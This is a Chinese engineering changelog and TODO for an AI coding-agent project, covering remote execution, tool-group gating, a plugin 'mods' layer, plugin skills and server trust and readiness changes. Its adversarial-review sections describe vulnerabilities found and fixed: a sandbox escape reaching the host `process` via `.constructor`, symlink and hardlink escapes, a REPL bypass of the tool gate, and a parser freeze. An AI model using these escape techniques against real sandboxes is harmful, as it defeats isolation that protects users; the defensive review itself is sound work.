③ 断线/取消/重连各一条判据；④ 未选中的形态写明触发条件（什么时候重开）。

**落地（2026-11-29）**：决策写在 `spec/remote-execution.md`（用户故事 + AC-1..4，已进 `check:spec-scenarios`）。
- **选 A（远端 server）**：A1 ssh 隧道（`D-19`）、A2 对外模式（`web-transport.md §8`）；**拒 B（远端 workspace）**，写明四条重开信号。
- **三前置定死**：凭证托管在远端但**不隔离**（设置页/token 等价录入权、key 可被 cwd 读出）；日志归远端且唯一真相
  （A2 容器重建会丢，列为缺口）；沙箱边界在远端，但「有 OS 栅栏」是部署事实（`REQUIRE` 缺省关、A2 为 `unshare·partial`）。
- **范围收紧**：A2 是单操作员托管、单活动工作区（全局 `activeRoot`/`effectiveProfile`），团队多用户留 `L-03`；
  **TUI 不是远端客户端**（进程内 AgentRunner），需另做 TUI over HTTP。
- **对抗**：Claude Code 挖出 P1×7 + P2×7（含「声称已有、实际不是」6 处）；文档已按证据降级并新增「已知缺陷」表。
- 三条客户端缺陷（远端根写进本机最近项目会起本地 host、拖拽送本地路径、Finder 本机打开）立为 `V-09`——**修完才谈云端可用**。

### `V-07` 工具组按需激活（P2，中）

**做法**：`DALUO_TOOL_GROUPS` 声明分组（未配置 ⇒ 零变化）；新增 `tools/activated` 事件，fold 出只增不减的
`activatedToolGroups`；`load_tools` 元工具（配置分组时注册，写事件、幂等）；**同一道门装在 `executeCall` 入口**
（request 隐藏 + dispatch 拒绝 + REPL 内层同门）；激活导致的工具面变化由既有 `prompt/system` 记录。

**对抗后修的三件事**：
- **P0**：组校验只在**全量装配目录**做一次——此前对每个收窄子会话重校验，验证者/子代理/角色/workflow node
  会因「组里有被收窄掉的工具」启动即抛。
- **P1**：REPL 内层 `replExec → executeCall` 曾绕过组门，门已下沉到 `executeCall`；`daluo mcp`（无会话）
  配置分组时**不暴露分组内工具**；workflow 波间门的 `runCommand` 也查组可见性。
- **P2**：`groups` 契约加 `.min(1)`、fold 对事件内重复组去重；并发 `load_tools` 可能各写一条事件（fold 无害，
  spec 已记）；子会话各自从空激活集开始、不继承母会话。

**判据**：AC-1..5（`spec/tool-groups.md`）＋ 13 条 `tool-groups.test.ts`；7 项真变异全红；未配置时工具面逐字节不变。

### `V-08` 文档检索最小面（P2，大）—— RAG 前置

**为什么**：`code-graph` 只覆盖代码符号；文档/知识库检索没有（`spec/embedding-sdk.md` 是「会话当库嵌入」，
不是向量检索，名字容易误导）。IM/云端问答要「问文档」时这是整层缺失。

**做法**：最小闭环 = 目录索引（先 FTS，向量后置且可选）+ 检索工具 + 引用（路径 + 行号，可 `read` 打开）
+ 增量更新（文件 mtime/hash）；索引是**派生物**（删了可重建，不进日志、不当真相）。

**判据**：① 建/增量/删除各一条；② 检索命中带引用可打开；③ 索引删掉重建后结果一致；④ 大目录有预算（不扫爆）；
⑤ 索引损坏 ⇒ 明确报错并可重建。

### `V-09` 远端客户端本地路径缺陷（P1，中）

**现状核对（2026-11-29，两轮）**：
- 第一轮：只盯着「菜单开的远端窗口」，得出 ①「远端根进不了本机最近」——**结论错了**。
- 第二轮（对抗审查）：`DALUO_REMOTE` 模式下**主窗口本身就是远端**，`认项目`/`切到项目` 会把远端根写进本机
  `recent-projects.json`；之后本地启动点它 → 本地 host 打开远端路径。① **成立**。
- ②拖拽本机路径进远端 prompt、③Finder 用主窗口根揭示本机项目、④「选择目录」把本机路径 POST 给远端、⑤ Dock 拖文件夹把本机路径 POST 给远端：**都成立**。

**做法**：抽 `remote-mode.ts` 单源纯函数（远程入口解析 / 远端模式 / 主窗口附加参数 / 可切换 / 可记录）；
主窗口与远端窗口都带 `--daluo-remote`（preload 暴露只读布尔）；远端窗口拖入返回空、回落**上传**，
选目录/切项目/Finder 一律拒绝并说明；最近项目**不记远端根**、读取时过滤本机不存在的目录；
远端 host 转发上传改 `arrayBuffer`（原 `text()` 会损坏二进制）。

**判据**：AC-1..6（见 `spec/remote-client.md`）：桥远端判定、拖入空/本地不变、选目录拒、Finder 拒、
`DALUO_REMOTE` 三入口、最近项目过滤、二进制字节逐一相同；8 项真变异全红。

### L 批：IM + 云端（V 之后，不先铺）

| 编号 | 项 | 前置 | 对应历史裁定 |
|---|---|---|---|
| `L-01` | IM 渠道接入：飞书 / 钉钉 / 企微 | `V-05` 渠道抽象（**已落**）；`V-08` 文档检索（**已落**） | **无**（渠道契约先例已落；`G5-14` 属 `L-02`，与本项无关——2026-11-29 纠正） |
| `L-02` | 云端执行后端：容器 / 云沙箱 | `V-06` 形态决策（**已落**，答了 `G5-14` 三前置） | `G5-14` 远端执行（三前置已由 `spec/remote-execution.md` 逐条答） |
| `L-03` | 多租户服务：用户 / 凭证库 / 访问策略 | 依赖 `L-02` | `G9-43` 多租户（未重开） |
| `L-04` | MCP / Skill Hub：安装与装配分离 | 依赖 `V-04` 与插件系统 | 无 |

**排期原则**：L 批不先动工；每项开工前先把对应历史裁定（`G5-14` / `G9-43`）从「排低」改成「立项」并写触发证据，
避免两份账本各说各话。

### 兼容层交接（2026-12-01，round 17）

已完成：`ctx.mods` 插件化、插件包加载、`$.ui`（status/toast/open/close/invalidate/log/blit）、`$.store`、`$.fs`、`$.clock`（now/after/every）、`$.noun.event`、`$.command.register`（声明 + 执行，见下）、`turn.complete`。

**`command.run` 执行面（2026-12-01，AC-32）**：
- `$.command.register(name,{description,run})` 存 handler（`run` 非函数直接抛）；handler 留在 context 内，声明面只导出 `description`。
- `ModManager.运行命令(id,name,args)`：一次 `runInContext`（5s）执行 `run(args)`，应用 status/树/store/命令声明；未知 id / 未知 name / 缺 `run` 都报可读原话；超时或抛错清掉半截状态。
- TUI：静态命令表新增 `/mods`——不带参数列出 `id · 命令 — 说明`，`/mods <id> <命令> [参数…]` 执行并回执；无命令面的入口如实说。
- 桌面：`POST /mods/event` 增 `kind=command`（`key`=命令名、`value`=参数串，可省），走同一个 `运行命令`。
- 判据：`packages/core/test/mods.test.ts` 的 `[AC-32]` 4 条（应用 status/树/store 且 store 跨重载持久、未知 id/name/缺 run、抛错原话与死循环 5s 预算、run 内动态注册立即可执行）；`packages/cli/test/tui-mods-command.test.ts` 3 条（列表/解析执行/错误与用法）；`packages/server/test/mods-routes.test.ts` 1 条（参数到位、状态带更新、未知命令 ok:false）。`npm run typecheck` 0 错误。

**`$.prompt.fill/submit` 输入框面（2026-12-01，AC-33）**：
- `$.prompt.fill(text)` 填 TUI 的 editor / 桌面 `draft`；`$.prompt.submit()` 提交当前输入；同帧 fill+submit 在沙箱与 store 两层合并为「直接提交这段文本」（不赌渲染时序）。
- 请求一次性：store 存 `{id,seq,kind,text?}`，TUI 按 seq 消费；桌面只在 `GET /mods?prompt=1` 时读走并清（Dock 那路不带 flag，不会抢）。
- 判据：core `[AC-33]` 3 条（fill/submit 一次性、同帧合并、非字符串与 100000 上限）+ 反例（空串合法=清空）；server `[AC-32]` 增 `value:null` 与 POST 401；`npm run typecheck` 0 错误。

**CC 对抗验收（2026-12-01，通道恢复后补做）**：
- 通道根因是 magpie 代理（`127.0.0.1:3425`）没起；起来后 CC 子 agent 可正常读写仓库。
- 命令面验收（P1）：①超时/丢弃帧只回滚 store、status/toast/open 会泄漏到下一帧 → 抽 `丢弃帧()` 统一清整帧（超时/oversize/解析失败四路共用）；②AC-30「重复/超限」测试名不副实 → 补重名/第 33 条用例。P2 已修：`value:null` 视为无参、零命令 mod 的 `/mods <id>` 提示、超时下界断言、回滚预算改 100ms。
- 加载面验收（P0/P1）：①**`__fsHostRef` 是宿主函数，可经 `.constructor` 逃到宿主 `process`** → 桥函数摘原型链（`Object.setPrototypeOf`）；②更深一层：**宿主 `Error` 跨 realm 抛进 mod**，`e.constructor.constructor` 同样能拿回宿主 `process` → 桥只返回 JSON 字符串（`{ok,value}`/`{ok:false,error}`）、context 自己抛 Error，补 `[AC-1]` 回归；③symlink 指向包外可加载 → `realpath` 二次判定；④manifest 声明全无效时回退扫包根源码 → 加 `declared` 标记。P2 已修：root manifest 坏不拖垮子包、包级 warning 只打一次、`..foo` 不误判越界、同 basename id 冲突加序号、`/configHome/mods`→`/plugins` 文档漂移。
- 能力面验收（P1/P2）：AC-18 toast 在 TUI 被排在 status 之后（测试还把错序钉死）→ 两条渲染路径改为 toast 在前、测试断言同步；AC-22 `设面板(null)` 原来静默无效、无面板时 `close()` 清不掉 open → `设面板` 不再早退；AC-24 写侧跟 symlink 逃逸 + 写按字符/读按字节 → `realpath` 复检 + 统一按字节；AC-29 退订只减计数 → 真 splice；AC-27/28 定时回调新画的 Button 按不了 → 定时帧补 `提交回调`；另修：丢弃帧补清 `prompt`、status 截 500、剪枝按实例自己的树（不再用跨 mod 并集）、`deps.mods()` 也进 try。回归测试 7 条（`CC 对抗验收回归`）+ 既有 AC 用例，core mods 112 条。

**`$.turn.abort` 收当前轮（2026-12-01，AC-34）**：
- TUI：`applyMods` 传 `收当前轮: interrupt.abort`——单轮进程，button/命令/钩子里都能收；`InterruptController.abort()` 空闲 no-op、同轮幂等、不退出。
- 桌面：`派发mod钩子`/`派发prompt提交` 带上本 run 的 `abort` 作为钩子期覆盖（`manager.钩子(..., {收当前轮})`，嵌套派发恢复上一层）；按钮/命令事件没有会话上下文，不提供收轮（边界）。
- 判据：core `[AC-34]` 3 条（默认目标/钩子覆盖/原因截 200）、interrupt 1 条、server 1 条；`npm run typecheck` 0 错误。

**CC `commands/*.md` → 提示词命令（2026-12-01，AC-35）**：
- 解析 `commands/<name>.md` 的 frontmatter（`description` / `argument-hint`）+ 正文模板；命令面 id = 包名。
- 执行 `manager.运行命令(包名, 命令, 参数)`：展开 `$ARGUMENTS`（整段）/`$1..$9`（按空白切词），无占位符而给参数则追加；展开结果经 `$.prompt.fill+submit` 一次性交付输入框（桌面 `GET /mods?prompt=1` 消费），不偷偷发给模型。
- 坏 frontmatter/空正文/非法文件名/重名只告警不加载；展开后 >100000 字符拒绝。
- 判据：`packages/core/test/mods-command-md.test.ts` 6 条（解析/展开/转义）、core 集成 3 条、server 端到端 1 条、TUI 列表 1 条；typecheck 0 错误。

**code-modernization 移植夹具（2026-12-01，自建）**：
- 上游源码本地不可得（全仓只有本仓待办引用），按此前实测的能力面**自建**夹具：
  `packages/core/test/fixtures/plugins/code-modernization/` = 12 个命令 md + `pane.js`
  （`$.ui.blit` 画 Raster 迁移地图、`$.store` 存进度、`$.fs` 读工作区 `map.json`、`$.clock.after` 定时刷新、命令 `advance`）。
- 判据：`packages/core/test/mods-port-fixture.test.ts` 4 条——12 条命令全进命令面（id=包名、argument-hint 保留）、
  Raster cells = columns×rows、命令执行展开模板经 `$.prompt` 交付、`advance` 推进 store、定时回调读到最新 store。
- 不声称逐字移植上游、也不声称能力面全覆盖（`.js` 走编译直通）：它钉的是「真实插件形状能被完整装载并运行」；
  降级路径（没有 map.json）也钉住：合法空地图 + toast 说明，不把 mod 判坏。

**桌面命令页签（2026-12-01，AC-36）**：
- Dock 新增「命令」页签：列出 `GET /mods` 的 commands（mod 命令 + CC 命令 md），按 id/名称/说明筛选；
  选中后填参数点「执行」发 `POST /mods/event kind=command`，执行完广播 `daluo:mods-changed` 重拉。
- 判据：`packages/web/test/modCommands.test.ts` 6 条（摊平排序/筛选/行文案与空态、请求体、执行结果归一化、成败都广播）；
  场景闸已登记该文件。
- 对抗验收修复：页签持久化白名单补 `cmd`（刷新不再丢）、失败原话就地显示、执行中禁用防重复、参数改多行并挡 IME Enter、
  首帧「加载中」与空命令面分开、revision 旧帧不覆盖新帧。

### mods 兼容层剩余全项（2026-12-01，用户「我全要」）

| 优先级 | 项 | 现状/为什么 |
|---|---|---|
| **P0-1** | ✅ `$.ui.open` 一次性消费（AC-37） | 帧里读清 + store 单调 seq + web 两处拉取器共用「已见 seq」去重；面板收起仍清掉 |
| **P0-2** | ✅ 跨 mod `$.noun` 广播（AC-38） | 发送方同步先收到，宿主帧后转发；深度 8/总量 64；定时回调也走同一通道 |
| **P0-3** | ✅ 多文件相对 `import`（AC-39） | 入口 esbuild bundle 内联相对 import；`packages:external` 裸模块保持外部引用；metafile+realpath 校验包内；helper 不算 mod |
| **P0-4** | ✅ `next()` 链式改值（AC-40） | 同一 mod 内逐 handler、跨 mod 按 id 顺序传递改写后的载荷；只影响观察，不改宿主行为 |
| **P1-1** | ✅ `$.fs` 写权限档（AC-41） | deny 报只读、写不跟 symlink、非法档 fail-closed；缺省仍可写；**目前只有库能力，CLI/server 未接开关** |
| **P1-2** | ✅ 热重载（AC-42） | watch `plugins/`、防抖 200ms、复用同一 store 重建；`.daluo-store` 不触发；关闭停监听 |
| **P1-3** | ✅ readline `chat` mod 面（AC-43） | 装配同一份 loader；`/mods` 列表/`status`/执行；启动打印状态行；退出 dispose；不渲染树/面板 |
| **P1-4** | ✅ 提示词命令视图门（AC-44） | 桌面非会话视图禁用并提示「需切回会话」；命令面带 prompt 标记；不排队不假成功 |
| **P2-1** | ✅ 真 Electron 窗口 e2e（AC-45） | `desktop:smoke:mods`：临时 XDG + 夹具插件，真窗口断言 mod 面板/命令页签/命令数（24 条断言通过） |
| **P2-2** | ✅ 子进程隔离（AC-1..10） | 子进程宿主 + 异步命令/事件/钩子 + 渲染态镜像；server/chat/TUI 三面走 `DALUO_MODS_ISOLATE=1`；prompt/toast/open/noun 全部镜像；边界：隔离模式无热重载/自动重启 |
| **P3-1** | ⏹️ IDE 端不做（2026-12-01 用户口径：只做桌面端和 TUI） | 保留「不做 IDE」定稿；IDEs 单独立项也不再排 |
| **P3-2** | ⏹️ `$.process.spawn` 不排入（用户口径未要求进程能力） | 保留「不做进程」定稿；隔离专项只做 mod 执行宿主，不向 mod 开放 spawn |
| **P3-3** | ✅ Markdown / TUI Input 光标（AC-46/47） | TUI Input 左右移动+中间插入+光标处退格；桌面 mod `Text` opt-in Markdown（无原始 HTML），未声明逐字；TUI 按原文 |
| **CC mods 吸收层（阶段 1）** | ✅ bridge 核心 + loader/manager + token-weather 真样例（AC-1..4） | `hooks.json modules` 自动加载、事件派发、band 发布到状态带；guard 的 `tool.call` deny 进决策；未服务成员点名报错；Pane/Raster/命令面已接；官方 code-modernization 手工探针能加载并渲染面板（blit/process/classic hooks 未服务）|
| **CC 插件真机翻新（测试平台）** | 🚧 评估 + 单模块验证 | preflight/assess 全量；StringInTextLogicService transform 86 tests / 56 等价 / verified；全量 rearchitect 未做（443 KSLOC，CodeWave 生成） |
| **最终验收** | ✅ `DALUO_TEST_MAX_WORKERS=6 npm run check` | 782 文件通过 / 1 skipped；8963 passed / 7 skipped；typecheck + 全套静态闸 + vitest 全绿（2026-12-01） |

**口径说明**：P3 两项是此前明确否决的能力（spec「不做」节），本次按用户「全要」重新排入，但**排在最后**且需要单独立项评审；P0/P1/P2 直接按序执行，每项提交后跑一次 Claude Code 对抗验收。

**兼容层收尾（2026-12-01，用户「全部执行完」）**：AC-30..AC-36 全部落地；每项提交后都用 Claude Code 子 agent 做过
对抗验收并修复（命令面 P1 丢弃帧残留/假通过测试、提示词命令 P1 二次替换/symlink、夹具 P1 降级路径、桌面页签 P1 持久化/失败不可见）。
最终 `npm run check` 全绿：**8910 passed / 7 skipped**（typecheck 0 错误）；已知边界见本节上方（命令执行同步 5s、
提示词命令依赖会话视图消费、跨 mod noun 广播、`$.ui.open` 既有重放缺陷）。

已知边界：`next` 链改写、fs 写权限档；命令/交互/钩子里注册 `$.clock` 会明确报错（宿主只在加载期排表）；
桌面 `GET /mods` 已带 `commands`、`kind=command` 也可调，但 web 还没有命令列表/执行入口（发现面只在 TUI）；`$.prompt.*` 请求只有「有输入框的 surface」会消费（桌面需会话视图挂载 ModBand），无消费端时请求留在 store。
readline `chat` 入口没有 mod 面；`.ui.open` 请求目前每帧重放（既有缺陷：桌面会被反复抢焦点，不在本刀范围）。

### 插件包内 skills（CC/Wave 吸收，2026-12-02）

**缺口**：mods loader 只扫 manifest / `hooks.json` / `commands/`，**不扫插件包里的 `skills/`**；daluo 的技能只从项目/用户
技能根加载。例：`procode-client-agent`（Wave：`.wave-plugin/plugin.json` + `skills/procode-client/SKILL.md` + `scripts/`）
装进 mods 是 0 个，依赖技能的能力不可用。

**落地**：
- `packages/core/src/skill/plugin-provider.ts` 的 `PluginSkillProvider`：扫 `<configHome>/plugins/<pkg>/skills/**/SKILL.md`，
  复用 `parseSkillMd`（frontmatter 缺失/坏回退目录名/正文首行）；`source = plugin:<包名>`；`resourceBase` = 技能目录。
- manifest 候选拆成两张表：mods 执行面仍只认 CC/大罗（`PLUGIN_MANIFEST_PATHS`）；skills 发现面额外认 Wave
  （`SKILL_PLUGIN_MANIFEST_PATHS`）。**Wave-only 包不会因此进 mods 执行面**（独立自审 P0 回归，AC-20 钉住）。
  没有 manifest 的目录不扫。
- 开关 `DALUO_PLUGIN_SKILLS`（默认关；1/on 开，坏值 fail loud）。CLI `skill-assembly` 与 server `buildSkills`
  在 FS provider **之后**注册（项目/用户同名技能先者胜）；关闭时零 IO、技能列表与改动前逐字一致。
- 正文/description 的 `${CLAUDE_PLUGIN_ROOT}` / `${WAVE_PLUGIN_ROOT}` 展开到插件包 realpath；加载期不执行脚本。
- listing 里插件来源渲染 `〔来源：plugin:<包名>〕`（模型可见）；项目/用户技能逐字不变。
- 同名顺序：包间按 manifest.name、包内按 SKILL.md 相对路径的**码点序** first-wins；warn 点名胜出者与输家路径。
- 安全：包根/manifest/SKILL.md realpath 校验、越界软链跳过并点名、目录软链不跟、单文件 ≤262144 字节、
  单次 ≤200 条技能、≤300 个目录、深度 ≤8；`complete:false` 只表示发现面不完整；每次 `list()` 重新扫盘，
  删除后旧候选 `get()` 返回 undefined（不悬空）。

**判据**：`packages/core/test/skill-plugin.test.ts` **14 条**（AC-20..25/27）、`packages/cli/test/plugin-skills.test.ts`
**4 条**（AC-22/26）、`packages/server/test/skill-plugin.test.ts` **6 条**（AC-22）；`npm run typecheck` 0 错误；
`DALUO_TEST_MAX_WORKERS=3 npm run check` 全绿：**787 文件通过 / 1 skipped，9010 passed / 7 skipped**（2026-12-02）。

**真机验收**：临时 XDG 装真实 Wave 插件 `procode-client-agent`，`DALUO_PLUGIN_SKILLS=1` 起真实 daluo 会话
（deepseek-flash），listing 显示 `procode-client〔来源：plugin:procode-client-agent〕`；模型先 `skill(procode-client)`、
再按展开后的 `${WAVE_PLUGIN_ROOT}` 执行 `status`：回执 `{"connected":false,"workdir":"…/app"}`；
无 start、无安装、无流水线。官方 `code-modernization`（无 skills）开关前后技能列表 `identical:true`（空）。
证据：`.scratch/plugin-skills-evidence/`（receipt.json / session.ndjson / receipt.png / registry-dump.json；
截图受系统屏幕录制权限限制，PNG 是回执渲染图并已标注）。

**边界**：本轮只做 skills；插件 `agents/` 与插件自带 MCP 声明**未接**，依赖它们的 skill 要明说缺口。
插件 manager 热重载不向技能 provider 推送，技能面在**下一次 run**生效。

### 插件 skills 对抗验收（2026-12-02，Claude Code 两组）

**方式**：两个独立 Claude Code 子 agent，一组打安全/边界/生命周期，一组打语义/接线/测试假绿；
仓库只读、夹具只写 `/tmp`。两份报告均**无 P0**，共确认 3 个 P1 + 1 个假绿。

**修复**：
- P1：`parseFrontmatter` 块标量遇到连续空行时每个空行都 `lines.slice().find()` ⇒ O(n²)，256KB 内即可冻住事件循环。
  改为一次反向扫描预计算「下一个非空行」，整份线性。
- P1：`读插件包` 用裸 `readFileSync` 读 manifest/hooks（FIFO 永久阻塞、巨型 JSON 吃内存），skills 面还顺带读了
  hooks/commands。改为「包内 + 普通文件 + ≤262144 字节」；新增 `仅元数据` 模式，skills 只读 manifest 的 name/version。
- P1：CLI 插件根用会话 env（含项目 `.env`）推 XDG，settings/mods/FS 用户根用进程 env ⇒ 同一插件两个目录。
  改为只算一次 `configHome = 显式注入 ?? userConfigDir()`，FS 与插件共用；新增「会话 XDG ≠ 进程 XDG」回归。
- 假绿：server「开关开 + 无 skillRoots ⇒ 只含插件技能」没有用户/项目技能阴性对照；补 `<configHome>/skills`
  与 `<cwd>/.daluo/skills` 两条反例，并补 `configDir ≠ opts.configHome` 用例。
- 加固：技能名控制字符/超长拒绝、正文二进制/NUL 拒绝、warn 文本剥控制字符；目录/技能上限截断置
  `complete:false`；普通文件 list 阶段也 realpath；软链只对 SKILL.md 做 realpath；跳过 `node_modules`/`.git`；
  `allowlist: []` 不再扫描；`check-spec-scenarios` 不再把注释掉的 `it(...)` 当测试引用。

**判据**：新增 AC-28；三份测试 core 18 / cli 5 / server 7；`spec-scenarios-gate` 加注释假绿用例。
红证：在 HEAD 的临时 worktree 跑新 AC-28 ⇒ **4 failed / 14 skipped，exit 1**；修复后全绿。
`DALUO_TEST_MAX_WORKERS=3 npm run check` 全绿：**787 文件通过 / 1 skipped，9017 passed / 7 skipped**（2026-12-02）。

**边界补齐（2026-12-02 追加）**：`plugins/` 条目数上限 100（`PLUGIN_SKILL_MAX_PACKAGES`，超限置
`complete:false`）；`nlink > 1` 的硬链接拒绝（`realpath` 无法证明 inode 在包内）。对应 AC-24 两条回归。

### serve 对外形态审查修复（下游 2026-12-02 清单 #1/#2/#8/#10；`postmortem/0017`）

**缺口**：下游把 `daluo web` 以对外模式接进容器/K8s，审查清单十条里四条是 bug / 纪律不一致（逐条对照源码核实属实）：
①声明了 `DALUO_SERVE_PUBLIC_ORIGIN` 却没设 `DALUO_SERVE_TOKEN` ⇒ 静默退回进程内随机 token（只打印在本机启动行，
云端没人看得到：`/health` 200、业务调用一律 401）；②`/health` 被信任围栏挡（kubelet 直连 Pod IP 的 Host 不带域）
⇒ Pod 永远 NotReady；③不传 `--cwd` 时工作根静默继承设置里上次的项目、零行日志；④provider 设置页的项目根走另一条链
（`opts.cwd ?? process.cwd()`，跳过「记住的工作区」）。

**落地**：
- `resolveServeToken(raw, trust)`：trust 非空而 token 为空 ⇒ 启动时抛，报错点名两个旋钮（与 `resolveServeHost` 的
  「非 loopback 必须先声明公开源」同级）。本机形态逐字不变；校验留在命令层，seam 不拦（嵌入方自己取 `launchToken` 是正当用法）。
- 围栏例外**按路由声明**：`RouteDef.fence: 'liveness'`（`routes.ts`），只许挂在 `public` 上（建表时抛）；派发先查表
  再过围栏，把声明转交 `evaluateTrust(input, policy, { liveness })`。**只在对外模式成立、只豁免判据一（Host 允许集）、
  只有 `/health` 一条**；缺 Host / Origin / `Sec-Fetch-Site`、`/auth` 与业务面、本机模式全部照旧。
- 句柄 `workspaceRoot()` / `workspaceRootSource()`（`'cwd' | 'settings' | 'process' | 'switched'`），`switchRoot` 记
  `switched`；`serveStartupLines` 末尾多一行「工作区根：<路径>（<来源>）」，`runServeCommand` 接线。
  **不做 fail loud**（静默继承是既有功能，要钉死传 `--cwd`）。
- `providerRoutes` 的 `projectRoot` 统一到 `activeRoot`（同一个旋钮不许两个入口两套待遇）。
- spec：`spec/web-transport.md` §2 / §3 / §4 / §8 + Testing Decisions；`spec/settings.md` 决策 3 修订补一段。

**没修（形态边界，待决策）**：#3 不支持跨源、#4 公开源单值、#5 `/chat` 无并发闸、#6 `maxDurationMs` 是回合边界判据不是闹钟、
#7 `/health` 不表达就绪、#9 活动根是进程级的——逐条带证据记在 `spec/web-transport.md` §8「对外形态的已知边界」。
要翻哪一条先在那里立决策。

**判据**（先红后绿）：修前真实进程复现三份（`postmortem/logs/0017-repro-issue1-before.txt`、`postmortem/logs/0017-repro-issue2-before.txt`、
`postmortem/logs/0017-repro-issue8-10-before.txt`）；七个测试文件共 108 条，修前 **18 红 / 90 绿**（`postmortem/logs/0017-red.txt`）
→ 修后 **108 绿**（`postmortem/logs/0017-green.txt`）。变异 9 处全红（`postmortem/logs/0017-mutations.txt`，各 exit=1，
还原 md5 一致），其中 M3 抓出一次**空红**（建表校验那条判据被 `defs()` 辅助函数吃掉字段，改成直接构造 `RouteDef`）。
新增/改动：`packages/server/test/trust.test.ts`、`packages/server/test/routes.test.ts`、
`packages/server/test/trust-public.test.ts`（含裸 socket 真 HTTP 的 kubelet 形态）、`packages/server/test/provider-models.test.ts`、
`packages/server/test/workspace-root-source.test.ts`（新）、`packages/cli/test/serve.test.ts`、
`packages/cli/test/serve-public-e2e.test.ts`（新，真起进程）。
`npm run check` 全绿：**789 文件通过 / 1 skipped，9031 passed / 7 skipped**，typecheck 0 错误（2026-12-02；数字取自在 `7a545d3f`
叠加本改动的那次实测——同日另一笔提交 `e3921008` 在其之后落地，实现提交经 pre-commit 全量检查放行）。本条目先行入库：另一会话按路径提交 `18f6de36` 时带走了当时暂存的 `TODO.md`，实现与判据在紧随其后的提交里。

### 跨源 API 面（Bearer-only，2026-12-02，`spec/web-transport-api-plane.md`）

**缺口**：下游平台的主链路是**浏览器直连沙箱**（前端 `qtp.<ingress>`、沙箱 `qtp-sandbox-<id>.<ingress>`，同站子域 ⇒ 浏览器标的是
`Sec-Fetch-Site: same-site`），而对外模式要求 `Origin` 严格等于那一个公开源 ⇒ 列会话 / 发 prompt / 订阅事件流整条 403（seam 实测；
挡住它的是 Origin 判据，不是 cross-site 那条）。平台后端只负责下发地址、不转发对话流（转发的代价：SSE 长连接 × 用户数）。

**落地**：
- `DALUO_SERVE_TRUSTED_ORIGINS`（逗号分隔的**精确源**，不做后缀/通配）：`Origin` 在列表里 ⇒ **API 面**。
  只声明它不声明公开源 ⇒ 启动时抛；非法项（带路径/查询、非 http(s)、含 `*`、等于公开源本身）⇒ 抛并点名那个值。
- 围栏（`trust.ts`）：API 面放行并标 `plane: 'api'`；Host 判据不放宽；`Sec-Fetch-Site: cross-site` **原样保留**
  （用户口径：真跨站页面必须挡 ⇒ 受信源必须与公开源同站，跨注册域的前端走后端转发）。
- 派发层（`server-handle.ts`）：API 面**只认 Bearer**——验证器认出的 cookie / local 一律当没认出来（落点在派发层：`decideAuth` 与四档语义
  一行不动，装配方自己注入的验证器也自动受约束）；预检 `OPTIONS` + `Access-Control-Request-Method` 免认证回 204
  （`Allow-Methods` / `Allow-Headers` 回显或缺省清单 / `Max-Age: 600`）；每个响应（含 401/403/404/500）带 `Allow-Origin` +
  `Vary: Origin` + `Expose-Headers: x-daluo-bytes, x-daluo-excluded`，不设 `Allow-Credentials`；`/auth` 标 `plane: 'ui'`（API 面 403）；
  `/mods` 两条 cookie 档路由在 API 面自然 401（spec 写明，不是缺陷）。
- 命令层：`runServeCommand` 把旋钮交给策略解析；启动行多一行「跨源 API 面（只认 Bearer、不认 cookie）：…」。
- 前端契约（写在 spec 里）：SSE 用 `fetch` 读流（`EventSource` 带不了 `Authorization`），重连要手写、用 `?since=<seq>` 续传；
  `x-accel-buffering: no` 已有，nginx 类 Ingress 不用额外关缓冲。

**判据**（先红后绿）：`packages/server/test/api-plane.test.ts` 12 条（seam + 真 HTTP 裸 socket 预检）+ `serve.test.ts` 2 条 +
`serve-public-e2e.test.ts` 1 条；修前 **11 红 / 4 绿**（四条阴性对照修前修后都绿：未声明源 403、本机模式不变、界面面不变、无 Origin 不变）
→ 修后 **59 绿**。变异 **14 处全红**（`.scratch/api-plane-evidence/mutations.txt`、`mutations-m13-recheck.txt`）：受信列表形同虚设 /
不标 API 面 / 不忽略 cookie / cross-site 让路 / Host 判据被绕过 / 预检不认标志 / `/auth` 不拦 / 401 不带 CORS / 服务间也不认 cookie /
设了 Allow-Credentials / 没有 Max-Age / 命令层不交旋钮 / 启动行不接受信源 / 不校验形态。其中「启动行不接受信源」第一轮**没红**
（只钉了纯函数，没钉 `runServeCommand` 的接线），补源码级接线判据后复验红——与 `收尾兜底` 那次同一个形状。
`npm run check` 全绿：**790 文件通过 / 1 skipped，9056 passed / 7 skipped**，typecheck 0 错误（2026-12-02；同一天与另一会话的重活叠跑时，同一份代码曾因负载让 `mods-hot-reload` 的两条轮询用例超时，此为之后一轮的全绿）。。

### 就绪探针 `GET /ready`（下游 2026-12-02 清单 #7；`spec/web-readiness.md`）

**缺口**：`/health` 恒返 `{ok:true}`，只表达存活；下游跑进 K8s 后，readiness probe 只能打 `/health`，等于没有——实例「起来了但干不了活」
（工作区没了、只读挂载、凭据不全）要等第一条 `/chat` 500 才暴露。`spec/b3-server-history.md` 的 `P1-77` 当时不做就绪探针的理由是
「没有部署工件」，前提已变，已在其原文上加了修订注记。

**落地**（参考 LiteLLM 的三层：存活不查依赖 / 就绪免认证低细节 / 「模型通不通」另有要认证的端点）：
- `packages/server/src/readiness.ts`：纯函数 `evaluateReadiness`（根存在可读 / `.daluo/sessions` 建得出来可写 / 配置目录可写 / 凭据齐全），
  四项全过 200 `{status:'ready',checks}`，否则 **503** `{status:'not_ready',checks,code:'service-unavailable'}`；**不打模型**、不带绝对路径与凭据。
- 路由 `GET /ready`：`auth: 'public'` + `fence: 'readiness'`（kubelet 直连 Pod IP 同样不判 Host）；API 面照常带 CORS 头。
- `RouteFence` 增 `readiness`；`TrustOptions.liveness` 改名 **`probe`**（存活与就绪共用一个豁免，叫 liveness 名不副实）。
- 错误码词表新增 503 的缺省码 `service-unavailable`（基座第一次用 503；`json()` 对 503 没缺省码会抛成 500——这条是补 503 对照判据时抓到的）。
- `/health` 一个字不动。路由表判据：`public` 恰好三条、`fence` 恰好两条、内建路由 107 条。

**判据**（先红后绿）：`packages/server/test/readiness.test.ts` 10 条（纯函数直喂 + seam + 本地 mock 上游证明 `/provider/test` 真打而 `/ready` 不打）；
变异 10 处全红（`.scratch/api-plane-evidence/readiness-mutations*.txt`）：丢围栏例外 / 把缺失的根建出来 / 文件当目录 / 用户配置不算 / 永远 ready /
永远 200 / 503 缺省码拿掉 / 泄漏绝对路径 / `/health` 多字段 / 派发层只认 liveness。其中两处教训：AC-8 第一版把「装配建配置目录」错归给 `/health`
（对照点改到装配之后）；M8 第一版变异落在仓库根没打中（换打响应形状后复验红）。
